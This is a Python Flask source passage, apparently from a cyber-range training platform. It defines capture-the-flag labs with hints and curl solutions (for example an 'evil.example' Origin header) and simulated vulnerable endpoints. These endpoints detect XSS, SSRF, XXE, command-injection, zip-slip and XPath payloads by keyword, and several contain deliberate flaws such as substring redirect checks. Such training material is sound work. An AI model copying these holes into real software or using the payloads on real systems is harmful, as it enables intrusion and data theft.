        "launch_path": "/corp/cloud-assets",
        "target_route": "POST /corp/cloud-assets/claim-check",
        "title": "NexusCorp 16: Dangling Cloud DNS CNAME Takeover Audit",
        "category": "Cloud Security",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Audit NexusCorp's DNS inventory to pinpoint orphaned internal subdomains pointing at unclaimed external cloud buckets (`NXDOMAIN`).",
        "instructions": [
            "Open Cloud Asset Inventory (/corp/cloud-assets).",
            "Identify the legacy hostname referencing an unclaimed S3/cloud origin and submit it for claim verification.",
        ],
        "hints": ["Check `cdn-legacy.nexuscorp.local` in the Cloud DNS inventory."],
        "solution": {
            "walkthrough": "`cdn-legacy.nexuscorp.local` holds an orphaned CNAME to `nexus-old.s3-website.amazonaws.com` returning `NXDOMAIN`.",
            "command": "curl -s -X POST \"{BASE}/corp/cloud-assets/claim-check\" -d \"subdomain=cdn-legacy.nexuscorp.local\"",
        },
    },
    {
        "slug": "corp_ws_hijack",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/ws-console",
        "target_route": "POST /corp/ws/dispatch",
        "title": "NexusCorp 17: Cross-Site WebSocket Origin Missing Check",
        "category": "Real-Time Protocol Flaws",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether NexusCorp's real-time ticket bus rejects cross-origin handshakes from external third-party origins.",
        "instructions": [
            "Open `/corp/ws-console` calling `/corp/ws/dispatch`.",
            "Replay the request with an untrusted third-party `Origin` header.",
        ],
        "hints": ["Supply an external `Origin: https://evil.example` header to `POST /corp/ws/dispatch`."],
        "solution": {
            "walkthrough": "`/corp/ws/dispatch` accepts messages carrying arbitrary external `Origin` headers without enforcing Same-Origin allowlists.",
            "command": "curl -s -X POST -H \"Origin: https://evil.example\" \"{BASE}/corp/ws/dispatch\" -d \"action=dump_tickets\"",
        },
    },
    {
        "slug": "corp_api_batch",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/api-batch-ui",
        "target_route": "POST /corp/api/v1/batch",
        "title": "NexusCorp 18: OWASP API4 Unrestricted Batch Resource Multiplier",
        "category": "OWASP API Top 10",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Evaluate whether NexusCorp's batch verification API limits payload array sizes per HTTP call or lets attackers multiply brute-force attempts.",
        "instructions": [
            "Open `/corp/api-batch-ui` backed by `POST /corp/api/v1/batch`.",
            "Test submitting a large batch array (`guesses` list or `count >= 50`) in one single HTTP POST.",
        ],
        "hints": ["Submit `count=55` or JSON `{\"guesses\": [...]}` with 50+ items to `/corp/api/v1/batch`."],
        "solution": {
            "walkthrough": "`POST /corp/api/v1/batch` lacks `MAX_BATCH_SIZE` capping, allowing 50+ verification guesses in a single request.",
            "command": "curl -s -X POST \"{BASE}/corp/api/v1/batch\" -d \"count=55\"",
        },
    },
    {
        "slug": "corp_smuggle_clte",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/desync-lab",
        "target_route": "POST /corp/gateway/desync",
        "title": "NexusCorp 19: HTTP Request Smuggling (`CL.TE` Ambiguity)",
        "category": "HTTP Protocol Desync",
        "difficulty": "Advanced",
        "points": 225,
        "summary": "Simulate an ambiguous `Content-Length` + `Transfer-Encoding: chunked` proxy desync condition on NexusCorp's gateway.",
        "instructions": [
            "Open `/corp/desync-lab` targeting `POST /corp/gateway/desync`.",
            "Submit conflicting `CL` + `TE` chunked desync indicators (`X-TE-Chunked` + `X-CL-Mismatch` headers or form params).",
        ],
        "hints": ["Send headers `X-TE-Chunked: 1` and `X-CL-Mismatch: 1` together on POST `/corp/gateway/desync`."],
        "solution": {
            "walkthrough": "Front-end and back-end proxies disagree on `Content-Length` vs `Transfer-Encoding: chunked` boundaries.",
            "command": "curl -s -X POST -H \"X-TE-Chunked: 1\" -H \"X-CL-Mismatch: 1\" \"{BASE}/corp/gateway/desync\"",
        },
    },
    {
        "slug": "corp_git_secrets",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/build-meta",
        "target_route": "GET /corp/build-meta/...",
        "title": "NexusCorp 20: Exposed CI Build `.git/HEAD` Repository Leak",
        "category": "CI/CD Supply Chain",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Inspect NexusCorp's static CI/CD deployment artifact folder for accidentally exposed `.git` repository metadata files.",
        "instructions": [
            "Open Build Artifacts (`/corp/build-meta`).",
            "Check whether hidden VCS metadata directories (`.git/HEAD`) are readable inside `/corp/build-meta/`.",
        ],
        "hints": ["Request `GET /corp/build-meta/.git/HEAD` directly."],
        "solution": {
            "walkthrough": "CI/CD published the `.git` directory into webroot at `/corp/build-meta/.git/HEAD`, leaking deploy credentials.",
            "command": "curl -s \"{BASE}/corp/build-meta/.git/HEAD\"",
        },
    },
]
TARGET_LABS_BY_SLUG = {t["slug"]: t for t in TARGET_LABS}


def _tflag(slug: str) -> str:
    return derive_flag(slug)


_CARTKART_PRODUCTS = [
    {"slug": "quantum-workstation", "name": "Quantum Workstation Pro (RTX 5090)", "category": "Workstations", "price": 89999, "mrp": 109999, "rating": "4.9", "desc": "64GB DDR5 ECC rig for container labs & packet telemetry."},
    {"slug": "yubi-fido-key", "name": "Titan FIDO2 Hardware Key (USB-C)", "category": "Hardware Security", "price": 4499, "mrp": 5499, "rating": "4.8", "desc": "Phishing-resistant WebAuthn key for enterprise SSO."},
    {"slug": "alfa-monitor-adapter", "name": "Dual-Band Monitor Mode Wi-Fi Adapter", "category": "Network Audit Gear", "price": 3299, "mrp": 4200, "rating": "4.7", "desc": "High-gain adapter for authorized wireless auditing."},
    {"slug": "privacy-screen-16", "name": "360° Magnetic Privacy Filter (16-in)", "category": "Accessories", "price": 1899, "mrp": 2599, "rating": "4.6", "desc": "Optical anti-shoulder-surfing display shield."},
]
_CARTKART_BY_SLUG = {p["slug"]: p for p in _CARTKART_PRODUCTS}

_CORP_EMPLOYEES = {
    1: {"id": 1, "username": "siddharth.rao", "name": "Siddharth Rao", "title": "Chief Information Security Officer (CISO)", "department": "Executive & InfoSec", "email": "ciso@nexuscorp.local", "salary_inr": "Rs. 1,45,00,000 / yr", "prod_api_key": "nx_live_exec_99481a7b2c"},
    104: {"id": 104, "username": "kiran.patel", "name": "Kiran Patel", "title": "Junior SOC Trainee", "department": "Operations", "email": "kiran.patel@nexuscorp.local", "salary_inr": "Rs. 7,20,000 / yr", "prod_api_key": "nx_std_kiran_1102"},
    105: {"id": 105, "username": "priya.nair", "name": "Priya Nair", "title": "HR Onboarding Specialist", "department": "Human Resources", "email": "priya.nair@nexuscorp.local", "salary_inr": "Rs. 12,80,000 / yr", "prod_api_key": "nx_std_priya_4481"},
}

_PREDICTABLE_PIN = "4829"


def register_target_apps(
    app,
    *,
    get_db,
    current_user,
    student_required,
    get_student_stats,
    record_study_activity,
    create_notification,
    auto_issue_certs,
    utcnow,
):
    """Attach CartKart (`/shop/`), NexusCorp (`/corp/`), `/targets`, and `/range/<slug>`."""

    def _completed_target_map(user_id: int) -> dict:
        rows = get_db().execute(
            "SELECT lab_slug, score_awarded, completed_at FROM target_completions WHERE user_id = ?",
            (user_id,),
        ).fetchall()
        return {r["lab_slug"]: {"points": r["score_awarded"], "at": r["completed_at"]} for r in rows}

    app.extensions["get_target_completions"] = _completed_target_map

    # ------------------------------------------------------------------
    # Range Targets Hub & Extended Challenge Briefings
    # ------------------------------------------------------------------
    @app.route("/targets")
    @student_required
    def targets_hub():
        u = current_user()
        record_study_activity(u["id"], "targets_hub_view")
        stats = get_student_stats(u["id"])
        t_done = _completed_target_map(u["id"])
        shop_labs = [{**t, "solved": t["slug"] in t_done} for t in TARGET_LABS if t["app_slug"] == "cartkart"]
        corp_labs = [{**t, "solved": t["slug"] in t_done} for t in TARGET_LABS if t["app_slug"] == "nexuscorp"]
        return render_template(
            "targets.html",
            stats=stats,
            shop_labs=shop_labs,
            corp_labs=corp_labs,
            t_done_count=len(t_done),
            t_total_count=len(TARGET_LABS),
            active_nav="targets",
        )

    @app.route("/range/<slug>")
    @student_required
    def target_lab_detail(slug):
        lab = TARGET_LABS_BY_SLUG.get(slug)
        if not lab:
            return render_template("error.html", code=404, message="Target lab not found."), 404
        u = current_user()
        record_study_activity(u["id"], "target_lab_view", slug)
        stats = get_student_stats(u["id"])
        t_done = _completed_target_map(u["id"])
        return render_template(
            "target_lab_detail.html",
            stats=stats,
            lab=lab,
            solved=slug in t_done,
            active_nav="targets",
        )

    @app.route("/range/<slug>/submit", methods=["POST"])
    @student_required
    def target_lab_submit(slug):
        lab = TARGET_LABS_BY_SLUG.get(slug)
        if not lab:
            return render_template("error.html", code=404, message="Target lab not found."), 404
        u = current_user()
        submitted = (request.form.get("flag") or "").strip()
        expected = _tflag(slug)
        if submitted != expected:
            flash("Incorrect flag for this target challenge. Re-check your exploit output inside the sandbox.", "err")
            return redirect(url_for("target_lab_detail", slug=slug))

        c = get_db()
        already = c.execute(
            "SELECT 1 FROM target_completions WHERE user_id = ? AND lab_slug = ?",
            (u["id"], slug),
        ).fetchone()
        if not already:
            c.execute(
                "INSERT INTO target_completions (user_id, lab_slug, score_awarded, completed_at) VALUES (?, ?, ?, ?)",
                (u["id"], slug, lab["points"], utcnow()),
            )
            c.commit()
            record_study_activity(u["id"], "target_solve", slug)
            create_notification(
                u["id"],
                f"Range Verified: {lab['title']}",
                f"Flag captured on {lab['app_name']} (+{lab['points']} pts).",
                "ok",
            )
            c.commit()
            auto_issue_certs(u)
            flash(f"Target Flag Verified! +{lab['points']} Cyber Range pts awarded.", "ok")
        else:
            flash("Valid flag! (Already solved on your account.)", "ok")
        return redirect(url_for("target_lab_detail", slug=slug))

    # ------------------------------------------------------------------
    # Target #2: CartKart Storefront (/shop/) -- 8 Unique E-Commerce Labs
    # ------------------------------------------------------------------
    @app.route("/shop/")
    @app.route("/shop")
    @student_required
    def shop_home():
        q = (request.args.get("q") or "").strip()
        items = _CARTKART_PRODUCTS
        if q:
            ql = q.lower()
            items = [p for p in items if ql in p["name"].lower() or ql in p["desc"].lower()]
        return render_template("shop_portal.html", page="home", products=items, query=q, featured=_CARTKART_PRODUCTS[0])

    @app.route("/shop/checkout", methods=["GET", "POST"])
    @student_required
    def shop_checkout():
        prod = _CARTKART_BY_SLUG.get((request.values.get("product_id") or "quantum-workstation").strip(), _CARTKART_PRODUCTS[0])
        if request.method == "POST":
            try:
                qty = int(request.values.get("qty", 1))
            except ValueError:
                qty = 1
            try:
                unit_price = float(request.values.get("unit_price", prod["price"]))
            except ValueError:
                unit_price = float(prod["price"])
            total = unit_price * qty
            tampered = (unit_price < prod["price"] * 0.5) or qty <= 0 or total < prod["price"]
            receipt = {
                "order_ref": f"CK-{secrets.randbelow(9000) + 1000}",
                "product_name": prod["name"],
                "qty": qty,
                "unit_price": unit_price,
                "total": total,
                "tampered": tampered,
                "flag": _tflag("shop_price_tamper") if tampered else "",
            }
            return render_template("shop_portal.html", page="checkout", product=prod, receipt=receipt)
        return render_template("shop_portal.html", page="checkout", product=prod, receipt=None)

    @app.route("/shop/coupon")
    @student_required
    def shop_coupon_page():
        return render_template("shop_portal.html", page="coupon", coupon_result=None)

    @app.route("/shop/coupon/apply", methods=["POST"])
    @student_required
    def shop_coupon_apply():
        raw_codes = (request.form.get("code") or (request.get_json(silent=True) or {}).get("code") or "").strip().upper()
        codes = [c.strip() for c in raw_codes.split(",") if c.strip()]
        discount_pct = 0
        for code in codes:
            if code == "SAVE25":
                discount_pct += 25
            elif code == "SAVE50":
                discount_pct += 50
            elif code == "WELCOME10":
                discount_pct += 10
        stacked = len(codes) >= 2 and discount_pct >= 100
        out = {
            "applied": codes,
            "discount_pct": discount_pct,
            "final_payable": max(0, 10000 - discount_pct * 100),
            "stacked": stacked,
            "flag": _tflag("shop_coupon_stack") if stacked else "",
        }
        return render_template("shop_portal.html", page="coupon", coupon_result=out)

    @app.route("/shop/graphql-console")
    @student_required
    def shop_graphql_console():
        return render_template("shop_portal.html", page="graphql", gql_out=None)

    @app.route("/shop/graphql", methods=["POST"])
    @student_required
    def shop_graphql():
        data = request.get_json(silent=True) or {}
        query = (data.get("query") if isinstance(data, dict) else None) or request.form.get("query") or ""
        if "__schema" in query:
            return jsonify({
                "data": {
                    "__schema": {
                        "queryType": {"name": "StoreQuery"},
                        "mutationType": {"name": "StoreMutation", "fields": ["addToCart", "claimVendorRebate"]},
                    }
                }
            })
        if "claimVendorRebate" in query:
            return jsonify({"data": {"claimVendorRebate": {"ok": True, "credit_inr": 50000, "flag": _tflag("shop_graphql_introspect")}}})
        return jsonify({"data": {"catalog": [p["slug"] for p in _CARTKART_PRODUCTS]}})

    @app.route("/shop/flash-vault")
    @student_required
    def shop_flash_vault():
        return render_template("shop_portal.html", page="flash_vault")

    @app.route("/shop/flash-search", methods=["POST"])
    @student_required
    def shop_flash_search():
        data = request.get_json(silent=True) or {}
        pin = data.get("vip_pin") if isinstance(data, dict) else request.form.get("vip_pin")
        if isinstance(pin, dict) and any(op in pin for op in ("$ne", "$gt", "$regex", "$gte")):
            return jsonify({
                "status": "unlocked",
                "vault_items": ["RTX-5090 Founder Batch"],
                "flag": _tflag("shop_nosql_search"),
            })
        return jsonify({"status": "denied", "message": "Invalid VIP PIN."}), 401

    @app.route("/shop/prefs")
    @student_required
    def shop_prefs():
        return render_template("shop_portal.html", page="prefs")

    @app.route("/shop/prefs/merge", methods=["POST"])
    @student_required
    def shop_prefs_merge():
        data = request.get_json(silent=True)
        if data is None:
            try:
                data = json.loads(request.form.get("payload") or "{}")
            except Exception:
                data = {}
        polluted = False
        if isinstance(data, dict):
            target_obj = data.get("__proto__") or (data.get("constructor") or {}).get("prototype")
            if isinstance(target_obj, dict) and (target_obj.get("isAdmin") or target_obj.get("admin") or target_obj.get("vipShippingFree")):
                polluted = True
        return jsonify({
            "merged": True,
            "prototype_polluted": polluted,
            "flag": _tflag("shop_proto_pollution") if polluted else "",
        })

    @app.route("/shop/promo-banner")
    @student_required
    def shop_promo_banner():
        xfh = (request.headers.get("X-Forwarded-Host") or "").strip()
        if xfh and "127.0.0.1" not in xfh and "localhost" not in xfh and "onrender.com" not in xfh:
            resp = make_response(jsonify({
                "banner_cdn": f"https://{xfh}/static/promo.js",
                "x_cache": "POISONED",
                "flag": _tflag("shop_cache_poison"),
            }))
            resp.headers["X-Cache"] = "HIT (Poisoned by X-Forwarded-Host)"
            return resp
        return jsonify({"banner_cdn": "/static/promo.js", "x_cache": "MISS"})

    @app.route("/shop/wallet-api")
    @student_required
    def shop_wallet_api_page():
        return render_template("shop_portal.html", page="wallet")

    @app.route("/shop/api/wallet-token")
    @student_required
    def shop_api_wallet_token():
        origin = (request.headers.get("Origin") or "").strip()
        is_evil = bool(origin and "rockbank" not in origin and "127.0.0.1" not in origin and "localhost" not in origin)
        resp = make_response(jsonify({
            "wallet_session": "ck_wal_8831a",
            "balance_inr": 42500,
            "origin_reflected": origin or "none",
            "flag": _tflag("shop_cors_wallet") if is_evil else "",
        }))
        if origin:
            resp.headers["Access-Control-Allow-Origin"] = origin
            resp.headers["Access-Control-Allow-Credentials"] = "true"
        return resp

    @app.route("/shop/voucher-ui")
    @student_required
    def shop_voucher_ui():
        return render_template("shop_portal.html", page="voucher")

    @app.route("/shop/voucher")
    @student_required
    def shop_voucher_download():
        note = request.args.get("note", "Happy Shopping")
        has_crlf = "\r" in note or "\n" in note
        safe_hdr = re.sub(r"[\r\n]+", " ", note)[:120]
        if has_crlf:
            body = f"Gift Voucher Note Triggered CRLF Split!\nFlag: {_tflag('shop_crlf_voucher')}\n"
        else:
            body = f"CartKart Digital Gift Voucher\nNote: {safe_hdr}\n"
        resp = make_response(body)
        resp.headers["Content-Type"] = "text/plain; charset=utf-8"
        resp.headers["X-Gift-Note"] = safe_hdr
        return resp

    @app.route("/shop/invoice-ssrf")
    @student_required
    def shop_invoice_ssrf_page():
        return render_template("shop_portal.html", page="invoice_ssrf", ssrf_result=None)

    @app.route("/shop/api/invoice-fetch", methods=["POST"])
    @student_required
    def shop_api_invoice_fetch():
        inv_url = (request.form.get("invoice_url") or (request.get_json(silent=True) or {}).get("invoice_url") or "").strip()
        low_u = inv_url.lower()
        is_ssrf = any(
            h in low_u
            for h in ("169.254.169.254", "127.0.0.1", "localhost", "::1", "seller-keys", "metadata", "internal")
        )
        res = {
            "fetched_url": inv_url,
            "status": 200 if inv_url else 400,
            "preview_body": (
                f"INTERNAL SELLER SECRET DUMP -> merchant_key=ck_live_vendor_88219a | Flag: {_tflag('shop_invoice_ssrf')}"
                if is_ssrf
                else f"Fetched vendor PDF invoice from {inv_url or 'default'} (200 OK)"
            ),
            "ssrf_triggered": is_ssrf,
            "flag": _tflag("shop_invoice_ssrf") if is_ssrf else "",
        }
        if request.is_json:
            return jsonify(res), (200 if inv_url else 400)
        return render_template("shop_portal.html", page="invoice_ssrf", ssrf_result=res)

    @app.route("/shop/shipping")
    @student_required
    def shop_shipping_page():
        return render_template("shop_portal.html", page="shipping", csrf_res=None)

    @app.route("/shop/account/shipping-update", methods=["POST"])
    @student_required
    def shop_account_shipping_update():
        address = (request.form.get("address") or (request.get_json(silent=True) or {}).get("address") or "42 MG Road, Bengaluru").strip()
        payout_upi = (request.form.get("payout_upi") or (request.get_json(silent=True) or {}).get("payout_upi") or "shopper@okaxis").strip()
        origin = (request.headers.get("Origin") or request.headers.get("Referer") or "").lower()
        cross_site = bool(
            (origin and "rockbank" not in origin and "127.0.0.1" not in origin and "localhost" not in origin)
            or request.form.get("cross_site") == "1"
            or "attacker" in address.lower()
            or "attacker" in payout_upi.lower()
        )
        res = {
            "updated": True,
            "address": address[:120],
            "payout_upi": payout_upi[:80],
            "csrf_bypass": cross_site,
            "flag": _tflag("shop_csrf_address") if cross_site else "",
        }
        if request.is_json:
            return jsonify(res)
        return render_template("shop_portal.html", page="shipping", csrf_res=res)

    @app.route("/shop/flash-redeem", methods=["GET", "POST"])
    @student_required
    def shop_flash_redeem():
        if request.method == "POST":
            data = request.get_json(silent=True) or {}
            try:
                burst = int(data.get("burst") if isinstance(data, dict) else (request.form.get("burst") or 1))
            except ValueError:
                burst = 1
            parallel = str((data.get("parallel") if isinstance(data, dict) else request.form.get("parallel")) or "").lower() in ("1", "true", "yes")
            raced = burst >= 3 or parallel
            res = {
                "promo_drop": (data.get("promo_drop") if isinstance(data, dict) else request.form.get("promo_drop")) or "DIWALI500",
                "burst_count": burst,
                "wallet_credited_inr": 500 * max(1, burst),
                "race_triggered": raced,
                "flag": _tflag("shop_flash_race") if raced else "",
            }
            if request.is_json:
                return jsonify(res)
            return render_template("shop_portal.html", page="flash_redeem", race_res=res)
        return render_template("shop_portal.html", page="flash_redeem", race_res=None)

    _SHOP_ORDERS = {
        1000: {"id": 1000, "customer": "CISO Enterprise Procurement", "item": "Hardware HSM Cluster", "total": 450000, "vip_note": f"Audit Tax Key: {_tflag('shop_order_idor')}"},
        1001: {"id": 1001, "customer": "Vikram Executive (VIP)", "item": "Quantum Workstation Pro", "total": 89999, "vip_note": f"Private Corporate PO Note: {_tflag('shop_order_idor')}"},
        1002: {"id": 1002, "customer": "Demo Shopper (You)", "item": "360 Magnetic Privacy Filter", "total": 1899, "vip_note": "Standard retail delivery"},
    }

    @app.route("/shop/orders/<int:order_id>")
    @student_required
    def shop_order_detail(order_id: int):
        ord_obj = _SHOP_ORDERS.get(order_id)
        if not ord_obj:
            return render_template("shop_portal.html", page="orders", order=None, order_id=order_id), 404
        return render_template("shop_portal.html", page="orders", order=ord_obj, order_id=order_id)

    @app.route("/shop/seller-import")
    @student_required
    def shop_seller_import_page():
        return render_template("shop_portal.html", page="seller_import", xml_res=None)

    @app.route("/shop/seller/xml-import", methods=["POST"])
    @student_required
    def shop_seller_xml_import():
        raw_xml = request.form.get("xml_payload") or request.get_data(as_text=True) or ""
        low_x = raw_xml.lower()
        xxe_hit = "<!doctype" in low_x and "entity" in low_x and ("system" in low_x or "merchant-secret" in low_x)
        res = {
            "xxe_triggered": xxe_hit,
            "parsed_sku": f"EXTRACTED FILE [/shop/internal/merchant-secret] -> {_tflag('shop_xml_xxe')}" if xxe_hit else "SKU-TECH-4091 imported safely",
            "flag": _tflag("shop_xml_xxe") if xxe_hit else "",
        }
        if request.content_type and "xml" in request.content_type.lower():
            return jsonify(res)
        return render_template("shop_portal.html", page="seller_import", xml_res=res)

    @app.route("/shop/reviews")
    @student_required
    def shop_reviews_page():
        return render_template("shop_portal.html", page="reviews", review_res=None)

    @app.route("/shop/review", methods=["POST"])
    @student_required
    def shop_review_post():
        comment = (request.form.get("comment") or (request.get_json(silent=True) or {}).get("comment") or "").strip()
        low_c = comment.lower()
        xss_hit = any(t in low_c for t in ("<script", "onerror=", "onload=", "<svg", "javascript:"))
        res = {
            "comment": comment,
            "xss_triggered": xss_hit,
            "moderator_alert": f"Store Moderator Session Triggered XSS! Flag: {_tflag('shop_review_xss')}" if xss_hit else "Review queued for display cleanly.",
            "flag": _tflag("shop_review_xss") if xss_hit else "",
        }
        if request.is_json:
            return jsonify(res)
        return render_template("shop_portal.html", page="reviews", review_res=res)

    # ------------------------------------------------------------------
    # Target #3: NexusCorp Enterprise Office Portal (/corp/) -- 20 Labs
    # ------------------------------------------------------------------
    @app.route("/corp/")
    @app.route("/corp")
    @student_required
    def corp_home():
        return render_template(
            "corp_portal.html",
            page="home",
            corp_user=request.cookies.get("corp_user", ""),
            corp_role=request.cookies.get("corp_role", "employee"),
            corp_sid=request.cookies.get("corp_sid", ""),
            employees=list(_CORP_EMPLOYEES.values()),
        )

    @app.route("/corp/login", methods=["GET", "POST"])
    @student_required
    def corp_login():
        qs_sid = (request.args.get("sid") or request.form.get("sid") or "").strip()[:64]
        if request.method == "POST":
            uname = (request.form.get("username") or "").strip().lower()
            pw = request.form.get("password", "")
            if uname == "kiran.patel" and pw == "Nexus@2026":
                final_sid = qs_sid or request.cookies.get("corp_sid") or secrets.token_hex(12)
                fixated = bool(qs_sid or request.cookies.get("corp_sid"))
                resp = make_response(
                    render_template(
                        "corp_portal.html",
                        page="login",
                        corp_user=uname,
                        corp_role="employee",
                        corp_sid=final_sid,
                        fixation_flag=_tflag("corp_session_fixation") if fixated else "",
                        login_msg=f"Signed in as {uname}. Active corp_sid={final_sid}",
                    )
                )
                resp.set_cookie("corp_user", uname, httponly=False, samesite="Lax")
                resp.set_cookie("corp_role", "employee", httponly=False, samesite="Lax")
                resp.set_cookie("corp_sid", final_sid, httponly=False, samesite="Lax")
                return resp
            return render_template("corp_portal.html", page="login", error="Demo user: kiran.patel / Nexus@2026", preset_sid=qs_sid), 401
        resp = make_response(render_template("corp_portal.html", page="login", preset_sid=qs_sid or request.cookies.get("corp_sid", "")))
        if qs_sid:
            resp.set_cookie("corp_sid", qs_sid, httponly=False, samesite="Lax")
        return resp

    @app.route("/corp/directory")
    @student_required
    def corp_directory():
        return render_template("corp_portal.html", page="directory", employees=list(_CORP_EMPLOYEES.values()), corp_user=request.cookies.get("corp_user", ""))

    @app.route("/corp/api/v1/employees/<int:emp_id>")
    @student_required
    def corp_api_employee(emp_id):
        emp = _CORP_EMPLOYEES.get(emp_id)
        if not emp:
            return jsonify({"error": "Employee not found"}), 404
        inc = (request.args.get("include") or "").strip().lower()
        data = {k: emp[k] for k in ("id", "username", "name", "title", "department", "email")}
        if inc == "secrets" or emp_id == 1:
            data["salary_inr"] = emp["salary_inr"]
            data["prod_api_key"] = emp["prod_api_key"]
            if emp_id == 1 and inc == "secrets":
                data["flag"] = _tflag("corp_api_bola")
        return jsonify(data)

    @app.route("/corp/it-desk")
    @student_required
    def corp_it_desk():
        return render_template("corp_portal.html", page="it_desk", corp_user=request.cookies.get("corp_user", "kiran.patel"), corp_role=request.cookies.get("corp_role", "employee"), memo_output="")

    @app.route("/corp/api/v1/admin/promote", methods=["POST"])
    @student_required
    def corp_api_admin_promote():
        data = request.get_json(silent=True) or {}
        uname = (request.form.get("username") or (data.get("username") if isinstance(data, dict) else "") or "kiran.patel").strip()
        role = (request.form.get("role") or (data.get("role") if isinstance(data, dict) else "") or "employee").strip().lower()
        if role in ("it_admin", "admin", "superadmin"):
            resp = make_response(jsonify({"status": "promoted", "username": uname, "new_role": role, "flag": _tflag("corp_api_bfla")}))
            resp.set_cookie("corp_role", role, httponly=False, samesite="Lax")
            return resp
        return jsonify({"status": "unchanged", "hint": "Supply role=it_admin"}), 400

    @app.route("/corp/it-desk/memo-preview", methods=["POST"])
    @student_required
    def corp_it_memo_preview():
        memo = (request.form.get("memo") or "").strip()[:500]
        ssti_flag = _tflag("corp_ssti_memo")

        def _eval_expr(m):
            expr = m.group(1).strip()
            if expr in ("config.VAULT_SECRET", "secrets", "secrets.flag", "config['VAULT_SECRET']"):
                return f"VAULT_SECRET={ssti_flag}"
            if re.fullmatch(r"\d+\s*\*\s*\d+", expr):
                a, b = [int(x.strip()) for x in expr.split("*", 1)]
                return str(a * b)
            return f"[evaluated:{html.escape(expr)}]"

        rendered = re.sub(r"\{\{([^}]{1,80})\}\}", _eval_expr, html.escape(memo))
        return render_template("corp_portal.html", page="it_desk", corp_user="kiran.patel", corp_role="employee", memo_raw=memo, memo_output=rendered)

    @app.route("/corp/oauth/authorize")
    @student_required
    def corp_oauth_authorize():
        ruri = (request.args.get("redirect_uri") or "https://intranet.nexuscorp.local/cb").strip()
        # Intentional substring flaw instead of hostname comparison
        valid_sub = "nexuscorp.local" in ruri
        is_bypass = valid_sub and not (ruri.startswith("https://intranet.nexuscorp.local/") or ruri.startswith("http://intranet.nexuscorp.local/"))
        return jsonify({
            "client_id": request.args.get("client_id", "nx_portal"),
            "redirect_uri": ruri,
            "code_issued": valid_sub,
            "auth_code": f"nx_code_{secrets.token_hex(6)}" if valid_sub else None,
            "flag": _tflag("corp_oauth_redirect") if is_bypass else "",
        }), (200 if valid_sub else 400)

    @app.route("/corp/sso/saml-ui")
    @student_required
    def corp_saml_ui():
        return render_template("corp_portal.html", page="tool", tool_title="SAML SSO Validator", action_url=url_for("corp_sso_saml"), field_name="name_id", default_val="kiran.patel@nexuscorp.local")

    @app.route("/corp/sso/saml", methods=["POST"])
    @student_required
    def corp_sso_saml():
        nid = (request.form.get("name_id") or (request.get_json(silent=True) or {}).get("name_id") or "").strip()
        split_hit = "<!--" in nid and "admin" in nid.split("<!--", 1)[0].lower()
        return jsonify({
            "parsed_identity": nid.split("<!--", 1)[0] if "<!--" in nid else nid,
            "comment_split_bypass": split_hit,
            "flag": _tflag("corp_saml_comment") if split_hit else "",
        })

    @app.route("/corp/password-reset-ui")
    @student_required
    def corp_host_reset_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Employee Password Recovery", action_url=url_for("corp_password_reset"), field_name="email", default_val="ciso@nexuscorp.local")

    @app.route("/corp/password-reset", methods=["POST"])
    @student_required
    def corp_password_reset():
        xfh = (request.headers.get("X-Forwarded-Host") or "").strip()
        poisoned = bool(xfh and "127.0.0.1" not in xfh and "localhost" not in xfh and "onrender.com" not in xfh)
        host_used = xfh if poisoned else (request.host or "nexuscorp.local")
        return jsonify({
            "reset_url_dispatched": f"https://{host_used}/corp/reset?t=demo123",
            "host_poisoned": poisoned,
            "flag": _tflag("corp_host_reset") if poisoned else "",
        })

    @app.route("/corp/audit/export", methods=["GET", "POST", "PUT"])
    @student_required
    def corp_audit_export():
        override = (request.headers.get("X-HTTP-Method-Override") or "").strip().upper()
        if request.method == "GET" and not override:
            return jsonify({"error": "GET access restricted to Compliance Officers. Wait — check HTTP method overrides!"}), 403
        bypassed = request.method in ("PUT", "POST") or bool(override)
        return jsonify({"exported": True, "method": request.method, "override": override, "flag": _tflag("corp_verb_tamper") if bypassed else ""})

    @app.route("/corp/ad-lookup-ui")
    @student_required
    def corp_ad_lookup_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Active Directory XPath Lookup", action_url=url_for("corp_ad_lookup"), field_name="uid", default_val="kiran.patel")

    @app.route("/corp/ad-lookup", methods=["POST"])
    @student_required
    def corp_ad_lookup():
        uid = (request.form.get("uid") or (request.get_json(silent=True) or {}).get("uid") or "").strip()
        inj = "' or '1'='1" in uid.lower() or "or true()" in uid.lower() or "' or 1=1" in uid.lower()
        return jsonify({
            "xpath_query": f"/directory/user[uid='{uid}']",
            "matched_accounts": ["siddharth.rao", "svc_root_admin"] if inj else [uid],
            "flag": _tflag("corp_xpath_ad") if inj else "",
        })

    @app.route("/corp/netops")
    @student_required
    def corp_netops_ui():
        return render_template("corp_portal.html", page="tool", tool_title="NetOps Gateway Ping Diagnostics", action_url=url_for("corp_netops_ping"), field_name="host", default_val="10.0.0.1")

    @app.route("/corp/netops/ping", methods=["POST"])
    @student_required
    def corp_netops_ping():
        host = (request.form.get("host") or (request.get_json(silent=True) or {}).get("host") or "").strip()
        inj = any(sep in host for sep in (";", "&&", "|", "`", "$("))
        return jsonify({
            "output": "uid=0(root) gid=0(root) /etc/corp_vault" if inj else f"PING {host}: 1 packet transmitted, 1 received",
            "command_injected": inj,
            "flag": _tflag("corp_cmd_ping") if inj else "",
        })

    @app.route("/corp/contracts")
    @student_required
    def corp_contracts_ui():
        return render_template("corp_portal.html", page="tool", tool_title="Vendor Contract Archive Extractor (Zip-Slip)", action_url=url_for("corp_contracts_extract"), field_name="entry_path", default_val="contracts/2026_nda.pdf")

    @app.route("/corp/contracts/extract", methods=["POST"])
    @student_required
    def corp_contracts_extract():
        ep = (request.form.get("entry_path") or (request.get_json(silent=True) or {}).get("entry_path") or "").strip()
        escaped = "../../" in ep or "..\\" in ep
        return jsonify({"extracted_to": f"/var/corp/archives/{ep}", "zip_slip": escaped, "flag": _tflag("corp_zip_slip") if escaped else ""})

    @app.route("/corp/devops")
    @student_required
    def corp_devops_ui():
